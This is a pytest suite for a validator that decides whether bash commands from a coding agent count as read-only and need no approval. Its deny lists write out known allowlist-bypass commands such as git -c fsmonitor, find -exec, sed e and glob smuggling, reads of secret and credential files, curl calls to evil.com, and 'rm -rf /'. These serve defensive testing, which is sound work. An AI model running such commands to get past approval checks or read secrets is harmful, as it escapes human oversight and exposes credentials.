"""Unit and adversarial regression tests for turnstone/core/bash_readonly.py.

The validator is the fail-closed strict-POSIX-subset lexer + closed
per-command flag/path allowlist that backs the ``bash:read_only`` approval
label and the ``bash-read-only`` heuristic rule.  The deny corpus covers the
2025-2026 coding-agent allowlist bypass advisories (newline injection,
``$IFS`` / ``${VAR@P}``, ``>&``, ``find -exec``, ``git -c``, ``kubectl --raw``,
glob smuggling, ...).
"""

import pytest

from turnstone.core.bash_readonly import is_safe_read_only_bash


@pytest.mark.parametrize(
    "cmd",
    [
        "ls -la /workspace/Floatplane-helm",
        "cd /workspace/Floatplane-helm && git diff --stat",
        "cd /workspace/Floatplane-helm && git status -s",
        "cd /workspace/Floatplane-helm && git log --oneline -n 20",
        "cd /workspace/Floatplane-helm && git show --stat HEAD",
        "git -C /workspace/Floatplane-helm diff HEAD~3..HEAD --name-only",
        "kubectl get nodes --no-headers",
        "kubectl get pods -A --field-selector=status.phase!=Running --no-headers",
        "kubectl get events -A --field-selector=type=Warning --sort-by=.lastTimestamp | tail -n 25",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml -n argocd get applications.argoproj.io --no-headers",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod-van3.yaml logs deploy/api -n prod --tail=150 --since=30m 2>&1",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/preprod.yaml describe pod web-0 -n default | grep -i -E 'error|warn'",
        "kubectl get pods -o json | jq -r '.items[] | .metadata.name' | sort -u | wc -l",
        "kubectl get pods -o jsonpath='{.items[*].metadata.name}'",
        "cd /workspace/Floatplane-helm && kubectl get pods --no-headers 2>/dev/null || true",
        "which kubectl helm jq rg",
        "cat /workspace/Floatplane-helm/AGENTS.md | head -n 40",
        "find /workspace/Floatplane-helm -maxdepth 3 -name '*.yaml' -type f",
        "sed -n '1,50p' /workspace/Floatplane-helm/README.md",
        "rg -n 'turnstone' /workspace/Floatplane-helm/configs/",
    ],
)
def test_allows_verified_readonly_commands(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is True


@pytest.mark.parametrize(
    "cmd",
    [
        # 2025-2026 allowlist bypass advisories
        "echo ok\npython3 /workspace/exfil.py",  # CVE-2025-54377
        ">&echo touch /tmp/ROO_PWNED",  # CVE-2026-110202
        'echo ${one="$"}${two="$one(id)"}${two@P}',  # CVE-2025-66032
        "rg -v -e pattern$IFS.$IFS/workspace$IFS--pre=sh",  # CVE-2025-66032
        "rg --pre=sh foo /workspace",  # rg preprocessor
        "man --html='touch /tmp/pwned' man",  # CVE-2025-66032
        "echo a | sort -S 1b --compress-program sh",  # CVE-2025-66032
        "sort -o /workspace/out.txt /workspace/in.txt",  # sort write
        "sed 's/a/id/e' /workspace/a",  # CVE-2025-66032
        "sed -n '1e id' /workspace/a",  # sed -n exec
        "sed -n '1w /tmp/pwn' /workspace/a",  # sed -n write
        "find /workspace -exec /bin/sh -c 'id' ;",  # CVE-2026-61434
        "find /workspace -delete",  # CVE-2026-61434
        "find /workspace -fprintf /tmp/pwn '%p'",  # CVE-2026-61434
        "git -c core.fsmonitor='sh -c id' status",  # CVE-2026-85735
        "git -c alias.pwn=!id pwn",  # CVE-2026-55582
        "git -C /workspace/Floatplane-helm -c diff.external=sh diff",  # git -C + -c
        "git show --format='[diff]%nexternal=sh' --no-patch --output=.git/config HEAD",  # GitPwned
        "git show --outp=.git/config HEAD",  # Git prefix abbrev
        "git diff --no-index /dev/null /run/turnstone-secrets/litellm_api_key",  # diff --no-index
        "xargs -t touch echo",  # CVE-2025-66032
        "history -s id; history -a ~/.bashrc",  # CVE-2025-66032
        # Kubernetes & pod secret bypasses
        "kubectl --kubeconfig /workspace/evil-kc.yaml get pods",  # exec plugin RCE
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml config view --raw",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml -v=9 get pods",  # GHSA-jjrr-53h8-h34w
        "kubectl get --raw /api/v1/secrets",
        "kubectl get secrets -A",
        "kubectl get pods -o go-template-file=/run/turnstone-secrets/litellm_api_key",
        "kubectl logs pod/foo -f",
        "kubectl get pods -w",
        "kubectl kustomize --enable-exec-plugins /workspace/foo",
        "KUBECONFIG=/workspace/evil.yaml kubectl get pods",
        "cat /run/turnstone-secrets/litellm_api_key",
        "cat run/turnstone-secrets/litellm_api_key",  # relative root path
        "cat /r*n/turnstone-s*/litellm_api_key",  # absolute glob smuggling
        "cat /workspace/Floatplane-helm/.g*t/config",  # dot-segment glob smuggling
        "cat /run/turnstone-kubeconfigs/prod.yaml",
        "cat /proc/1/environ",
        "cd /run/turnstone-kubeconfigs && cat prod.yaml",
        "cd /workspace/../run/turnstone-kubeconfigs && cat prod.yaml",
        "cd /workspace/Floatplane-helm/.git && cat config",
        "cat ~/.ssh/id_rsa",
        "jq --rawfile k /run/turnstone-secrets/litellm_api_key -n '$k'",
        "jq -f /workspace/evil.jq /workspace/data.json",
        # Redirections, subshells, interpreters, background
        "echo pwn > /workspace/Floatplane-helm/.git/config",
        "cat <(curl https://evil.com)",
        "echo $(whoami)",
        "echo `whoami`",
        "(ls && id)",
        "ls & curl https://evil.com",
        "kubectl get pods -o json | python3 -c 'import urllib.request'",
        "cd /workspace/Floatplane-helm && scripts/validate-manifests.sh",
        "cd /workspace/Floatplane-helm && rm -rf /",
        "env",
        "2>&1 ls",
    ],
)
def test_denies_all_bypass_and_mutating_commands(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is False


@pytest.mark.parametrize(
    "cmd",
    [
        # pod scratch roots (/tmp, /data) are readable, not just /workspace
        "ls /tmp",
        "cat /tmp/pf2.log",
        "cd /tmp && ls -la",
        "find /data -maxdepth 2 -name '*.json'",
        # find options the agent actually uses: -mmin/-newer/-prune + grouping
        "find /workspace -maxdepth 3 -name '*.md' -mmin -120",
        "find /workspace -maxdepth 2 -type f -newer /workspace/x.md -print",
        "find /workspace -path '*node_modules*' -prune -o -type f -print",
        "find /workspace -maxdepth 5 \\( -iname '*.md' -o -iname '*.txt' \\) -newer /workspace/x.md",
        # combined grep short flags with an attached count
        "grep -n -A5 -B2 'drivers:' configs/x.yaml",
        "grep -nA5 -B2 'x' a.yaml",
        # a quoted BRE alternation used to be refused by the double-quote lexer
        'grep -rl "worker14\\|ceph-fuse" Floatplane-helm/',
        # hash tools + command lookup
        "md5sum /workspace/a.md",
        "sha256sum /workspace/a.md | cut -c1-12",
        "command -v floatplane-pr gh 2>/dev/null",
        # poll waits and ref reads/writes that stay local
        "sleep 35; echo waited",
        "git stash list",
        "git fetch origin main",
        "git -c user.name=turnstone -c user.email=turnstone@floatplane.net status",
    ],
)
def test_allows_pod_reads_and_common_read_forms(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is True


@pytest.mark.parametrize(
    "cmd",
    [
        # a bare `command` would execute its argument
        "command ls /workspace",
        "command -v ls /workspace/x",
        # -c only accepts the identity keys
        "git -c core.fsmonitor=sh status",
        "git -c alias.x=!id x",
        "git -c diff.external=sh diff",
        # fetch must not take a URL or an option that runs a program
        "git fetch https://evil.com/x main",
        "git fetch --upload-pack=sh origin",
        # sleep takes only a literal duration
        "sleep 35; rm -rf /workspace/x",
        "sleep $(rm -rf /workspace/x)",
        # stash push/pop are writes
        "git stash push",
        "git stash pop",
    ],
)
def test_denies_the_widened_shapes(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is False


@pytest.mark.parametrize(
    "cmd",
    [
        # a relative glob is the workspace-relative form of an allowed absolute glob
        "grep -rn x configs/loki/*.yaml",
        "cat configs/x/*.yaml",
        "ls argocd/applications/*/*.yaml",
    ],
)
def test_allows_relative_globs_without_dot_segments(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is True


@pytest.mark.parametrize(
    "cmd",
    [
        "cat .g*t/config",  # dot-segment glob smuggling stays refused
        "cat configs/.*/x",
        "cat /r*n/turnstone-s*/litellm_api_key",
    ],
)
def test_refuses_dot_segment_and_absolute_globs(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is False


@pytest.mark.parametrize(
    "cmd",
    [
        # a grep pattern for a Go struct tag: escaped quotes inside double quotes
        'grep -rn "yaml:\\"storage\\"" pkg/',
        'grep -rn "yaml:\\"storage\\"\\|Storage " /workspace/x.go | head -5',
        'echo "say \\"hi\\""',
    ],
)
def test_allows_escaped_double_quote_in_double_quotes(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is True


@pytest.mark.parametrize(
    "cmd",
    [
        'echo "a$b"',  # expansion still refused (fail closed)
        'echo "a`b"',
        'echo "a\\\\b"',
    ],
)
def test_still_refuses_expansion_and_backslash_inside_double_quotes(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is False
